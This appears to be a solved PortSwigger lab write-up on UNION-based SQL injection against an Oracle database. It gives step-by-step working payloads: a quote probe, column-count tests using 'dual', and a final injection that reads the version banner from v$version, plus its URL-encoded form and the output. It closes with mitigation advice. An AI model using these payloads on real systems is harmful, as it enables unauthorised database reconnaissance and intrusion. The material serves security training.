# SQL injection — querying the database type and version (Oracle)

> 🇪🇸 [Versión en español](../README.md)

> **PortSwigger Web Security Academy lab** · Category: SQL injection · Difficulty: *Practitioner*
> Status: ✅ **Solved**

<img width="541" height="129" alt="image" src="https://github.com/user-attachments/assets/57eac348-5515-49de-ada5-9b5f61295e33" />

🔗 [Original lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle)

---

## 📋 Summary

This lab has a **SQL injection** vulnerability in the `category` parameter of the product filter. The goal is to demonstrate the impact of the vulnerability by **displaying the database version**, which in this case runs on **Oracle**.

It is solved with a **UNION-based** attack that retrieves the version string from Oracle's own `v$version` table.

---

## 🎯 Goal

Perform a SQL injection attack that retrieves the database type and version string and shows it in the response.

---

## 🔍 The vulnerability

The application filters products by category with a request like:

```
GET /filter?category=Gifts
```

Internally, the parameter value is concatenated straight into a SQL query, something equivalent to:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Since the input is neither sanitized nor parameterized, we can **close the string** with a single quote (`'`) and inject our own SQL.

---

## 🛠️ Methodology

### 1. Confirm the injection point

A single quote is added to the parameter to check that it breaks the query and causes an error:

```
/filter?category='
```

### 2. Find the number of columns

In a UNION attack, the injected `SELECT` must have **the same number of columns** as the original query. Columns are added one at a time until the response stops returning an error:

```sql
' UNION SELECT NULL FROM dual--
' UNION SELECT NULL,NULL FROM dual--   ✅ (2 columns)
```

> ⚠️ **Oracle quirk:** every `SELECT` statement needs a `FROM` clause. When no real table is queried, the dummy table `dual` is used.

The query works with **2 columns**.

### 3. Identify columns that accept text

Check which column accepts string values (so the version text can be dumped there):

```sql
' UNION SELECT 'a',NULL FROM dual--
```

### 4. Extract the version from `v$version`

Oracle exposes version information in the `v$version` view. The final payload retrieves the banner and places it in the first column:

```sql
' UNION SELECT BANNER, NULL FROM v$version--
```

---

## 🚀 Final payload

```
' UNION SELECT BANNER, NULL FROM v$version--
```

URL-encoded, as it travels in the request:

```
/filter?category=%27+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```

---

## 📤 Result

The application's response includes the Oracle version banners, confirming the exploitation:

```
CORE     11.2.0.2.0     Production
NLSRTL Version 11.2.0.2.0 - Production
Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production
PL/SQL Release 11.2.0.2.0 - Production
TNS for Linux: Version 11.2.0.2.0 - Production
```

> **Lab solved** 🎉 — Database: **Oracle Database 11g Express Edition 11.2.0.2.0**

---

## 🧠 Key takeaways

- **Each DBMS has its own way of querying the version.** Oracle uses `v$version` (or `SELECT banner FROM v$version`); in MySQL/MSSQL it would be `SELECT @@version`, and in PostgreSQL `SELECT version()`.
- In **Oracle** every `SELECT` requires a `FROM`; when there is no table, `dual` is used.
- In a **UNION** attack the number of columns must match, and at least one must accept the data type we want to extract (text).
- Fingerprinting the DBMS version is a key reconnaissance step: it determines which syntax and later exploitation vectors are valid.

---

## 🛡️ Mitigation

- **Parameterized queries / prepared statements:** never concatenate user input into SQL.
- **Validation and allowlists** for parameters with a known set of values (e.g. categories).
- **Principle of least privilege:** the application's DB account should not have access to views like `v$version`.
- **Error handling** that does not reveal internal database details.
- **WAF** as an extra defensive layer (not as a replacement for the above).

---

## 🗂️ Technical summary

| | |
|---|---|
| **Type** | SQL Injection (UNION-based) |
| **Vulnerable parameter** | `category` |
| **Endpoint** | `GET /filter` |
| **DBMS** | Oracle Database 11g Express Edition 11.2.0.2.0 |
| **Key table/view** | `v$version` (+ `dual`) |
| **Columns in the query** | 2 |
